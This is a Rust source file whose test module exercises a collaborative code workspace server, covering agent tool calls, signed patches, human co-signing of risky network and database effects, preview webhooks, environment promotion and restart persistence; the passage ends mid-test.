pub mod git;
pub mod object_store;
pub mod remote;
pub mod server;
mod transaction;
pub mod workspace;

pub use ket_crypto::persistence::write_atomic;
pub use object_store::{
    CheckpointWriteStats, ContentObjectStore, FrontierCheckpoint, NodeHeader,
};
pub use server::{serve_stdio, KetHttpDaemon};
#[allow(deprecated)]
pub use workspace::{canonical_client_edit_payload, canonical_human_cosign_payload};
pub use workspace::{
    canonical_preview_approval_payload, compute_webhook_signature, deliver_webhook_json,
    export_frontier_to_git, human_lens_status, init_ket_workspace, init_ket_workspace_in,
    init_ket_workspace_with_mode, land_human_lens, open_human_lens, sync_human_lens,
    verify_webhook_signature, HttpPreviewWebhookHook, InitKeyMode, KetWorkspaceServer,
    LocalLensManifest, McpProfile, PersistedKetConfig, WebhookConfig,
};

#[cfg(test)]
mod tests {
    use super::*;
    use ket_core::{FinalityState, SemanticGraph, VerificationResult, VerificationTimings, Witness};
    use ket_crypto::{
        issue_signed_cert, verify_lms_release_attestation, ActorKeyPair, CapabilityPolicy,
        LmsReleaseKeyPair,
    };
    use ket_lang::verify_ts_syntax_and_witnesses;
    use serde_json::{json, Value};
    use std::fs;
    use std::io::{Read, Write};
    use std::net::{TcpListener, TcpStream};
    use std::path::PathBuf;
    use std::process::Command;
    use std::sync::{Arc, Mutex};
    use std::thread;

    fn tsc_is_available() -> bool {
        let cmd = if cfg!(windows) { "tsc.cmd" } else { "tsc" };
        Command::new(cmd)
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success())
    }

    fn attach_oxc_fallback_if_no_tsc(ws: &mut KetWorkspaceServer) {
        if !tsc_is_available() {
            ws.set_custom_verifier(Some(Arc::new(
                |graph: &SemanticGraph, witnesses: &[Witness]| {
                    verify_ts_syntax_and_witnesses(graph, witnesses).unwrap_or_else(|e| {
                        VerificationResult {
                            ok: false,
                            type_errors: vec![e],
                            witness_results: vec![],
                            timings: VerificationTimings {
                                projection_ms: 0.0,
                                typecheck_ms: 0.0,
                                witnesses_ms: 0.0,
                                total_ms: 0.0,
                            },
                        }
                    })
                },
            )));
        }
    }

    fn http_post(daemon: &KetHttpDaemon, path: &str, body: &str) -> String {
        let host_port = daemon.addr.strip_prefix("http://").unwrap();
        let mut s = TcpStream::connect(host_port).unwrap();
        let auth = if path == "/rpc" {
            format!("Authorization: Bearer {}", daemon.token())
        } else {
            use hmac::{Hmac, Mac};
            let mut mac = Hmac::<sha2::Sha256>::new_from_slice(b"hook-key").unwrap();
            mac.update(body.as_bytes());
            format!("X-Hub-Signature-256: sha256={}", hex::encode(mac.finalize().into_bytes()))
        };
        let req = format!(
            "POST {path} HTTP/1.1\r\nHost: {host_port}\r\n{auth}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        s.write_all(req.as_bytes()).unwrap();
        let mut out = String::new();
        s.read_to_string(&mut out).unwrap();
        out.split("\r\n\r\n").nth(1).unwrap_or("").to_string()
    }

    #[test]
    fn full_rust_daemon_human_ide_loop_5verb_agent_persistence_git_export_and_lms_release() {
        let sample_src = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../sample-app/src");
        let store_tmp = tempfile::tempdir().unwrap();
        let key_home = tempfile::tempdir().unwrap();
        let ide_tmp = tempfile::tempdir().unwrap();
        let git_tmp = tempfile::tempdir().unwrap();

        let (cfg_path, key_path, _kp) =
            init_ket_workspace_in(store_tmp.path(), "human-dev", Some(key_home.path())).unwrap();
        assert!(cfg_path.exists());
        assert!(key_path.exists());
        assert!(key_path.starts_with(key_home.path().canonicalize().unwrap()));

        let mut ws = KetWorkspaceServer::new(
            &sample_src,
            Some(store_tmp.path().to_path_buf()),
            McpProfile::Agent,
        )
        .unwrap()
        .with_key_home(key_home.path());
        attach_oxc_fallback_if_no_tsc(&mut ws);
        ws.ensure_agent("agent-5verb").unwrap();

        let tool_names: Vec<String> = ws
            .get_tool_definitions()
            .iter()
            .filter_map(|t| t["name"].as_str().map(String::from))
            .collect();
        assert_eq!(
            tool_names,
            vec!["ket_explore", "ket_read", "ket_check", "ket_land", "ket_resolve"]
        );

        open_human_lens(&ws.registry, &ws.repo.graph, ide_tmp.path(), "F0").unwrap();
        let pricing_path = ide_tmp.path().join("pricing.ts");
        let mut p_text = fs::read_to_string(&pricing_path).unwrap();
        p_text.push_str("\nexport function humanTip(c: MoneyCents): MoneyCents {\n  return Math.floor(c * 0.15);\n}\n");
        fs::write(&pricing_path, p_text).unwrap();

        let (landed, files, _f) =
            land_human_lens(ide_tmp.path(), &mut ws, "human-dev", "Add humanTip from IDE").unwrap();
        assert_eq!(files.len(), 1);
        assert_eq!(landed.len(), 1);
        assert!(!ws.keys.has_private_key("human-dev"));

        let read_res = ws
            .call_tool(
                "ket_read",
                &json!({ "actorId": "agent-5verb", "symbol": "pricing::computeTax" }),
            )
            .unwrap();
        assert_eq!(read_res["nodeId"], "fn_pricing_computeTax");

        let land_res = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "agent-5verb",
                    "symbol": "pricing::computeTax",
                    "intent": "Rename computeTax -> calculateSalesTax",
                    "code": "export function calculateSalesTax(subtotalCents: MoneyCents): MoneyCents { return Math.floor(subtotalCents * 0.0825); }"
                }),
            )
            .unwrap();
        assert_eq!(land_res["ok"], true);

        let cust_path = ide_tmp.path().join("customers.ts");
        let mut c_text = fs::read_to_string(&cust_path).unwrap();
        c_text.push_str("\n// local wip\n");
        fs::write(&cust_path, c_text).unwrap();

        let (_updated, preserved) =
            sync_human_lens(&ws.registry, &ws.repo.graph, ide_tmp.path(), &ws.repo.frontier_id())
                .unwrap();
        assert!(preserved.iter().any(|p| p == "customers.ts"));
        assert!(fs::read_to_string(ide_tmp.path().join("orders.ts"))
            .unwrap()
            .contains("calculateSalesTax"));

        let mut lms = LmsReleaseKeyPair::generate("ket-prod-key").unwrap();
        let att = ws.sign_release_snapshot(&mut lms, "v0.2.0").unwrap();
        assert!(verify_lms_release_attestation(&lms.public, &att));

        let (sha, written, log_ok) = export_frontier_to_git(&ws, git_tmp.path()).unwrap();
        assert!(sha.len() >= 40);
        assert!(written >= 4);
        assert!(log_ok);

        ws.persist_all().unwrap();
        drop(ws);

        let mut ws2 = KetWorkspaceServer::new(
            &sample_src,
            Some(store_tmp.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert!(ws2.checkpoint_replayed_from >= 2);
        let status = ws2.call_tool("ket_status", &json!({})).unwrap();
        assert_eq!(status["logIntegrity"]["ok"], true);
        assert!(status["logIntegrity"]["checkedEntries"].as_u64().unwrap() >= 2);

        let cp = ws2
            .object_store
            .load_latest_checkpoint()
            .unwrap()
            .expect("expected persisted checkpoint");
        let subset = ws2
            .object_store
            .hydrate_subset(&cp, &["fn_pricing_computeTax".to_string()])
            .unwrap();
        assert_eq!(subset.nodes.len(), 1);
        assert_eq!(
            subset.get_node("fn_pricing_computeTax").unwrap().name,
            "calculateSalesTax"
        );
        let checkpoint_report = ws2
            .object_store
            .write_checkpoint(
                &ws2.repo.frontier_id(),
                ws2.repo.frontier_index,
                ws2.log.entries.len(),
                &ws2.repo.graph,
            )
            .unwrap();
        assert_eq!(checkpoint_report.new_blobs_written, 0);
        assert_eq!(
            checkpoint_report.deduplicated_blobs,
            ws2.repo.graph.nodes.len()
        );
    }

    #[test]
    fn http_daemon_and_vendor_neutral_preview_deploy_webhook_issue_9() {
        let sample_src = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../sample-app/src");
        let store_tmp = tempfile::tempdir().unwrap();

        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let hook_addr = listener.local_addr().unwrap();
        let received = Arc::new(Mutex::new(Vec::<Value>::new()));
        let rec_clone = received.clone();
        let hook_thread = thread::spawn(move || {
            if let Ok((mut stream, _)) = listener.accept() {
                let mut raw = Vec::new();
                let mut buf = [0u8; 4096];
                let mut expected_total = None;
                while let Ok(n) = stream.read(&mut buf) {
                    if n == 0 {
                        break;
                    }
                    raw.extend_from_slice(&buf[..n]);
                    if expected_total.is_none() {
                        if let Some(pos) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                            let head = String::from_utf8_lossy(&raw[..pos]);
                            let content_len = head
                                .lines()
                                .find_map(|line| {
                                    let (k, v) = line.split_once(':')?;
                                    k.eq_ignore_ascii_case("content-length")
                                        .then(|| v.trim().parse::<usize>().ok())
                                        .flatten()
                                })
                                .unwrap_or(0);
                            expected_total = Some(pos + 4 + content_len);
                        }
                    }
                    if expected_total.is_some_and(|total| raw.len() >= total) {
                        break;
                    }
                }
                let text = String::from_utf8_lossy(&raw);
                if let Some(body) = text.split("\r\n\r\n").nth(1) {
                    if let Ok(v) = serde_json::from_str::<Value>(body) {
                        rec_clone.lock().unwrap().push(v);
                    }
                }
                let _ = stream.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok");
            }
        });

        let mut ws = KetWorkspaceServer::new(
            &sample_src,
            Some(store_tmp.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        ws.ensure_agent("agent-http").unwrap();
        ws.add_deploy_webhook(format!("http://{hook_addr}/hook"));

        let shared = Arc::new(Mutex::new(ws));
        let mut daemon =
            KetHttpDaemon::start_with_auth(shared, 0, None, Some("hook-key".into())).unwrap();

        let edit_resp: Value = serde_json::from_str(&http_post(
            &daemon,
            "/rpc",
            &json!({
                "jsonrpc": "2.0",
                "id": 1,
                "method": "tools/call",
                "params": {
                    "name": "ket_edit",
                    "arguments": {
                        "actorId": "agent-http",
                        "module": "pricing",
                        "intent": "Preview promo helper",
                        "solveMode": "queue",
                        "code": "export function promoDeal(c: MoneyCents): MoneyCents { return Math.floor(c * 0.8); }"
                    }
                }
            })
            .to_string(),
        ))
        .unwrap();
        let edit_payload: Value =
            serde_json::from_str(edit_resp["result"]["content"][0]["text"].as_str().unwrap())
                .unwrap();
        let pid = edit_payload["patchId"].as_str().unwrap().to_string();

        let _ = http_post(
            &daemon,
            "/rpc",
            &json!({
                "jsonrpc": "2.0",
                "id": 2,
                "method": "tools/call",
                "params": {
                    "name": "ket_preview_create",
                    "arguments": {
                        "slug": "promo-deal",
                        "author": "agent-http",
                        "baseEnv": "prod",
                        "patchIds": [pid]
                    }
                }
            })
            .to_string(),
        );

        let _ = hook_thread.join();
        let hooks = received.lock().unwrap();
        assert_eq!(hooks.len(), 1, "Expected PreviewDeployWebhook to fire on preview create");
        assert_eq!(hooks[0]["kind"], "created");
        assert_eq!(hooks[0]["slug"], "promo-deal");

        let now_unix = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs();
        let cb_resp: Value = serde_json::from_str(&http_post(
            &daemon,
            "/api/preview/deployment",
            &json!({
                "slug": "promo-deal",
                "deliveryId": "deliv-issue9-1",
                "timestamp": now_unix,
                "deploymentId": "dep-promo-1",
                "previewUrl": "https://promo-deal.preview.kethub.dev",
                "status": "ready",
                "message": "Built in 4.2s"
            })
            .to_string(),
        ))
        .unwrap();
        assert_eq!(cb_resp["ok"], true);
        assert_eq!(
            cb_resp["preview"]["previewUrl"],
            "https://promo-deal.preview.kethub.dev"
        );

        daemon.stop();
    }

    #[test]
    fn reusing_an_old_name_preserves_the_renamed_node_with_distinct_id() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(src_dir.path().join("m.ts"), "export function f() { return 0; }\n").unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        ws.ensure_agent("a").unwrap();

        let created = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "a", "module": "m", "symbol": "g", "code": "export function g() { return 1; }" }),
            )
            .unwrap();
        assert_eq!(created["status"], "collapsed");
        let id_first = ws.resolve_symbol_alias("g").unwrap();

        let renamed = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "a", "module": "m", "symbol": "g", "code": "export function h() { return 1; }" }),
            )
            .unwrap();
        assert_eq!(renamed["status"], "collapsed");
        assert_eq!(ws.resolve_symbol_alias("h").unwrap(), id_first);
        assert!(ws.resolve_symbol_alias("g").is_none());

        let reused = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "a", "module": "m", "symbol": "g", "code": "export function g() { return 2; }" }),
            )
            .unwrap();
        assert_eq!(reused["status"], "collapsed");
        let id_second = ws.resolve_symbol_alias("g").unwrap();
        assert_eq!(ws.resolve_symbol_alias("h").unwrap(), id_first);
        assert_ne!(id_first, id_second);
    }

    #[test]
    fn two_f0_readers_form_superposition_instead_of_silently_overwriting() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(src_dir.path().join("m.ts"), "export function f() { return 0; }\n").unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        ws.ensure_agent("a").unwrap();
        ws.ensure_agent("b").unwrap();

        let r_a = ws
            .call_tool("ket_read", &json!({ "actorId": "a", "symbol": "f" }))
            .unwrap();
        let r_b = ws
            .call_tool("ket_read", &json!({ "actorId": "b", "symbol": "f" }))
            .unwrap();
        assert_eq!(r_a["baseFrontier"], "F0");
        assert_eq!(r_b["baseFrontier"], "F0");

        let land_a = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "a", "module": "m", "symbol": "f", "code": "export function f() { return 1; }" }),
            )
            .unwrap();
        assert_eq!(land_a["status"], "collapsed");

        let land_b = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "b", "module": "m", "symbol": "f", "code": "export function f() { return 2; }" }),
            )
            .unwrap();
        assert_eq!(land_b["status"], "superposition");
        assert_eq!(ws.repo.active_superpositions.len(), 1);
        assert!(ws.repo.graph.get_node("fn_m_f").unwrap().body.contains("return 1"));

        drop(ws);
        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        let mut request = json!({
            "actorId": "synth", "symbol": "f", "code": "export function f() { return 3; }"
        });
        let denied = ws.call_tool("ket_resolve", &request).unwrap();
        assert_eq!(denied["reason"], "unknown_actor_not_registered");
        assert!(ws.keys.get("synth").is_none());

        let key = ActorKeyPair::generate("synth").unwrap();
        let reviewer = ActorKeyPair::generate("reviewer").unwrap();
        ws.register_human_public_key(
            "reviewer",
            &reviewer.public_key_b64,
            ws.policies["a"].clone(),
        );
        let mut restricted = ws.policies["a"].clone();
        restricted.allowed_nodes = vec!["fn_m_other".to_string()];
        ws.register_public_key_agent("synth", &key.public_key_b64, restricted);
        let denied = ws.call_tool("ket_resolve", &request).unwrap();
        assert_eq!(denied["decision"]["kind"], "denied_out_of_scope");
        let ca = ActorKeyPair::generate("ca").unwrap();
        ws.add_trusted_ca(&ca);
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs();
        let cert = |node: &str| {
            issue_signed_cert(
                &ca,
                "res-cert",
                "synth",
                &key.public_key_b64,
                now - 1,
                now + 300,
                vec![node.to_string()],
            )
            .unwrap()
        };
        request["cert"] = json!(cert("*"));
        let denied = ws.call_tool("ket_resolve", &request).unwrap();
        assert_eq!(denied["decision"]["kind"], "denied_out_of_scope");
        ws.policies.remove("synth");
        request["cert"] = json!(cert("other"));
        let denied = ws.call_tool("ket_resolve_superposition", &request).unwrap();
        assert_eq!(denied["decision"]["kind"], "denied_out_of_scope");
        request["cert"] = json!(cert("fn_m_f"));
        let denied = ws.call_tool("ket_resolve", &request).unwrap();
        assert_eq!(denied["status"], "security_rejected");
        request["clientSignature"] = json!("invalid");
        assert_eq!(ws.call_tool("ket_resolve", &request).unwrap()["ok"], false);
        request["clientSignature"] = Value::Null;
        request["prepareOnly"] = json!(true);
        for (effect, reason) in [
            (
                "fetch('https://example.invalid')",
                "new_network_effect_requires_human_cosign",
            ),
            (
                "db.query('select 1')",
                "new_db_effect_requires_human_cosign",
            ),
        ] {
            let mut unsafe_request = request.clone();
            unsafe_request["code"] = json!(format!(
                "export function f() {{ void {effect}; return 3; }}"
            ));
            unsafe_request["humanCoSigned"] = json!(true);
            let denied = ws.call_tool("ket_resolve", &unsafe_request).unwrap();
            assert_eq!(denied["decision"]["reason"], reason);
            unsafe_request["humanCoSignerId"] = json!("reviewer");
            let prepared_auth = ws.call_tool("ket_resolve", &unsafe_request).unwrap();
            assert_eq!(prepared_auth["ok"], true, "{prepared_auth}");
            let mut auth: ket_core::LandingAuthorization =
                serde_json::from_value(prepared_auth["authorization"].clone()).unwrap();
            unsafe_request["humanCoSignature"] =
                json!(ket_crypto::sign_landing_approval(&mut auth, &reviewer).unwrap());
            let approved = ws.call_tool("ket_resolve", &unsafe_request).unwrap();
            assert_eq!(approved["ok"], true);
        }
        assert_eq!(ws.repo.frontier_id(), "F1");
        assert_eq!(ws.repo.active_superpositions.len(), 1);
        let prepared = ws.call_tool("ket_resolve", &request).unwrap();
        let mut patch: ket_core::CausalPatch =
            serde_json::from_value(prepared["unsignedPatch"].clone()).unwrap();
        request["clientSignature"] = json!(ket_crypto::sign_patch(&mut patch, &key).unwrap());
        request["prepareOnly"] = json!(false);
        let mut altered = request.clone();
        altered["code"] = json!("export function f() { return 4; }");
        assert_eq!(ws.call_tool("ket_resolve", &altered).unwrap()["ok"], false);
        let resolved = ws.call_tool("ket_resolve_superposition", &request).unwrap();
        assert!(ws.log.verify_integrity(Some(&ws.keys)).ok);
        assert_eq!(resolved["ok"], true);
        assert!(ws.repo.graph.get_node("fn_m_f").unwrap().body.contains("return 3"));
        let tips = ws.repo.tip_patch_ids_at("F2");
        drop(ws);
        let reopened = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert_eq!(reopened.repo.frontier_id(), "F2");
        assert_eq!(reopened.repo.tip_patch_ids_at("F2"), tips);
        assert!(reopened.repo.active_superpositions.is_empty());
        assert!(reopened.repo.pending_patches.is_empty());
        assert!(reopened.log.verify_integrity(Some(&reopened.keys)).ok);
    }

    #[test]
    fn previews_promotions_and_withdrawal_survive_immediate_restart() {
        let src = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        fs::write(
            src.path().join("m.ts"),
            "export function f() { return 0; }\n",
        )
        .unwrap();
        let open = || {
            KetWorkspaceServer::new(
                src.path(),
                Some(store.path().to_path_buf()),
                McpProfile::Full,
            )
            .unwrap()
        };
        let key_home = tempfile::tempdir().unwrap();
        let (_, _, human) =
            init_ket_workspace_in(store.path(), "reviewer", Some(key_home.path())).unwrap();
        let mut ws = open().with_key_home(key_home.path());
        attach_oxc_fallback_if_no_tsc(&mut ws);
        ws.ensure_agent("bot").unwrap();
        let edit = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId":"bot", "symbol":"f", "code":"export function f() { return 1; }"
                }),
            )
            .unwrap();
        assert_eq!(edit["ok"], true);
        let queued = ws.call_tool("ket_land", &json!({
            "actorId":"bot", "symbol":"f", "code":"export function f() { return 2; }", "solve":false
        })).unwrap();
        assert_eq!(queued["status"], "queued");
        drop(ws);
        let signature = human
            .sign_bytes(&canonical_preview_approval_payload("feature", "reviewer"))
            .unwrap();
        for (name, args) in [
            (
                "ket_preview_create",
                json!({"slug":"feature", "author":"bot", "patchIds":[edit["patchId"]]}),
            ),
            (
                "ket_preview_approve",
                json!({"slug":"feature", "approverId":"reviewer", "approverSignature":signature}),
            ),
            (
                "ket_preview_set_deployment",
                json!({"slug":"feature", "previewUrl":"https://example.invalid", "status":"ready"}),
            ),
            ("ket_promote", json!({"fromEnv":"dev","toEnv":"staging"})),
            (
                "ket_promote",
                json!({"previewSlug":"feature","toEnv":"prod"}),
            ),
            (
                "ket_preview_create",
                json!({"slug":"draft", "author":"bot", "patchIds":[queued["patchId"]]}),
            ),
            ("ket_withdraw", json!({"patchId":queued["patchId"]})),
        ] {
            let mut ws = open();
            attach_oxc_fallback_if_no_tsc(&mut ws);
            assert_eq!(ws.call_tool(name, &args).unwrap()["ok"], true);
            let before = ws.call_tool("ket_envs", &json!({})).unwrap();
            drop(ws);
            let after = open().call_tool("ket_envs", &json!({})).unwrap();
            assert_eq!(after["previews"], before["previews"], "{name}");
            assert_eq!(after["environments"], before["environments"], "{name}");
        }
        let ws = open();
        assert!(ws.repo.pending_patches.is_empty());
        assert!(ws.envs.previews["draft"].patch_ids.is_empty());
        assert_eq!(
            ws.envs.environments["prod"].patch_ids,
            [edit["patchId"].as_str().unwrap()]
        );
        assert_eq!(
            ws.envs.environments["staging"].patch_ids,
            ws.envs.environments["prod"].patch_ids
        );
    }

    #[test]
    fn sequential_commits_replay_cleanly_on_restart_without_false_superposition() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(src_dir.path().join("m.ts"), "export function f() { return 0; }\n").unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        ws.ensure_agent("a").unwrap();
        ws.ensure_agent("b").unwrap();
        let l1 = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "a", "module": "m", "symbol": "f", "code": "export function f() { return 1; }" }),
            )
            .unwrap();
        assert_eq!(l1["status"], "collapsed");
        let r_b = ws
            .call_tool("ket_read", &json!({ "actorId": "b", "symbol": "f" }))
            .unwrap();
        assert!(r_b["code"].as_str().unwrap().contains("return 1"));
        let l2 = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "b", "module": "m", "symbol": "f", "code": "export function f() { return 2; }" }),
            )
            .unwrap();
        assert_eq!(l2["status"], "collapsed");
        assert_eq!(ws.repo.frontier_id(), "F2");
        let mat_dev = ws
            .envs
            .materialize_graph(&ws.envs.environments["dev"].patch_ids)
            .unwrap();
        assert!(mat_dev.get_node("fn_m_f").unwrap().body.contains("return 2"));
        drop(ws);

        let reopened = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert_eq!(reopened.repo.frontier_id(), "F2");
        assert!(reopened.repo.active_superpositions.is_empty());
        assert!(reopened
            .repo
            .graph
            .get_node("fn_m_f")
            .unwrap()
            .body
            .contains("return 2"));
    }

    #[test]
    fn queued_patch_advanced_by_another_actors_land_is_logged_and_survives_restart() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(src_dir.path().join("m.ts"), "export function f() { return 0; }\n").unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        ws.ensure_agent("a").unwrap();
        ws.ensure_agent("b").unwrap();
        let queued = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "a", "module": "m", "symbol": "f", "solve": false, "code": "export function f() { return 1; }" }),
            )
            .unwrap();
        assert_eq!(queued["status"], "queued");

        let immediate = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "b", "module": "m", "symbol": "g", "code": "export function g() { return 2; }" }),
            )
            .unwrap();
        assert_eq!(immediate["status"], "collapsed");
        assert_eq!(ws.log.entries.len(), 2);
        drop(ws);

        let reopened = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert!(reopened
            .repo
            .graph
            .get_node("fn_m_f")
            .unwrap()
            .body
            .contains("return 1"));
        assert!(reopened.resolve_symbol_alias("g").is_some());
    }

    #[test]
    fn dev_checkpoint_recovery_never_leaks_unpromoted_edits_into_prod() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(src_dir.path().join("m.ts"), "export function f() { return 0; }\n").unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        ws.ensure_agent("a").unwrap();
        let landed = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "a", "module": "m", "symbol": "f", "code": "export function f() { return 1; }" }),
            )
            .unwrap();
        assert_eq!(landed["status"], "collapsed");
        assert!(ws.envs.environments["prod"].patch_ids.is_empty());
        assert!(ws
            .envs
            .materialize_graph(&ws.envs.environments["prod"].patch_ids)
            .unwrap()
            .get_node("fn_m_f")
            .unwrap()
            .body
            .contains("return 0"));
        ws.persist_all().unwrap();
        drop(ws);

        let reopened = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert!(reopened.envs.environments["prod"].patch_ids.is_empty());
        let prod_graph = reopened
            .envs
            .materialize_graph(&reopened.envs.environments["prod"].patch_ids)
            .unwrap();
        assert!(prod_graph
            .get_node("fn_m_f")
            .unwrap()
            .body
            .contains("return 0"));
        let dev_graph = reopened
            .envs
            .materialize_graph(&reopened.envs.environments["dev"].patch_ids)
            .unwrap();
        assert!(dev_graph
            .get_node("fn_m_f")
            .unwrap()
            .body
            .contains("return 1"));
    }

    #[test]
    fn concurrent_rename_and_body_edit_commute_through_real_ts_adapter() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(src_dir.path().join("m.ts"), "export function f() { return 0; }\n").unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        ws.ensure_agent("a").unwrap();
        ws.ensure_agent("b").unwrap();
        let queued = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "a", "module": "m", "symbol": "f", "solve": false, "code": "export function g() { return 0; }" }),
            )
            .unwrap();
        assert_eq!(queued["status"], "queued");

        let landed = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "b", "module": "m", "symbol": "f", "code": "export function f() { return 1; }" }),
            )
            .unwrap();
        assert_eq!(landed["status"], "collapsed");
        assert!(ws.repo.active_superpositions.is_empty());
        let node = ws.repo.graph.get_node("fn_m_f").unwrap();
        assert_eq!(node.name, "g");
        assert!(node.body.contains("return 1"));
    }

    #[test]
    fn human_lens_preserves_concurrent_sibling_edits_and_supports_deletes_and_new_files() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        let ide_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("m.ts"),
            "export function f() { return 0; }\nexport function g() { return 0; }\n",
        )
        .unwrap();
        fs::write(
            src_dir.path().join("extra.ts"),
            "export function obsolete() { return 9; }\n",
        )
        .unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        ws.ensure_agent("agent").unwrap();
        ws.ensure_agent("human").unwrap();
        open_human_lens(&ws.registry, &ws.repo.graph, ide_dir.path(), "F0").unwrap();

        let agent_edit = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "agent", "module": "m", "symbol": "f", "code": "export function f() { return 1; }" }),
            )
            .unwrap();
        assert_eq!(agent_edit["status"], "collapsed");

        let m_path = ide_dir.path().join("m.ts");
        let local = fs::read_to_string(&m_path)
            .unwrap()
            .replace("g() { return 0; }", "g() { return 2; }");
        fs::write(&m_path, local).unwrap();
        fs::remove_file(ide_dir.path().join("extra.ts")).unwrap();
        fs::write(
            ide_dir.path().join("fresh.ts"),
            "export function brandNew() { return 42; }\n",
        )
        .unwrap();

        let (landed, processed, _) = land_human_lens(ide_dir.path(), &mut ws, "human", "edit g, delete extra, add fresh").unwrap();
        assert_eq!(landed.len(), 3, "landed={landed:?} processed={processed:?}");
        assert!(ws.repo.active_superpositions.is_empty());
        assert!(ws.repo.active_causal_conflicts.is_empty());
        assert!(ws.repo.graph.get_node("fn_m_f").unwrap().body.contains("return 1"));
        assert!(ws.repo.graph.get_node("fn_m_g").unwrap().body.contains("return 2"));
        assert!(ws.repo.graph.get_nodes_by_module("extra").is_empty());
        assert!(!ws.repo.graph.find_by_name("brandNew").is_empty());
    }

    #[test]
    fn daemon_verification_enforces_ket_check_rejects_broken_code_and_settles_finality() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("pricing.py"),
            "def compute_total(subtotal: int) -> int:\n    return subtotal + 10\n",
        )
        .unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        ws.ensure_agent("agent-py").unwrap();
        ws.ensure_agent("restricted-bot").unwrap();
        ws.policies.insert(
            "restricted-bot".to_string(),
            CapabilityPolicy {
                allowed_nodes: vec!["other_node".to_string()],
                allow_new_network_effect: false,
                allow_new_db_effect: false,
                protected_witnesses: vec![],
            },
        );

        let denied_check = ws
            .call_tool(
                "ket_check",
                &json!({
                    "actorId": "restricted-bot",
                    "module": "pricing",
                    "symbol": "compute_total",
                    "code": "def compute_total(subtotal: int) -> int:\n    return subtotal + 20\n"
                }),
            )
            .unwrap();
        assert_eq!(denied_check["ok"], false);

        let broken_check = ws
            .call_tool(
                "ket_check",
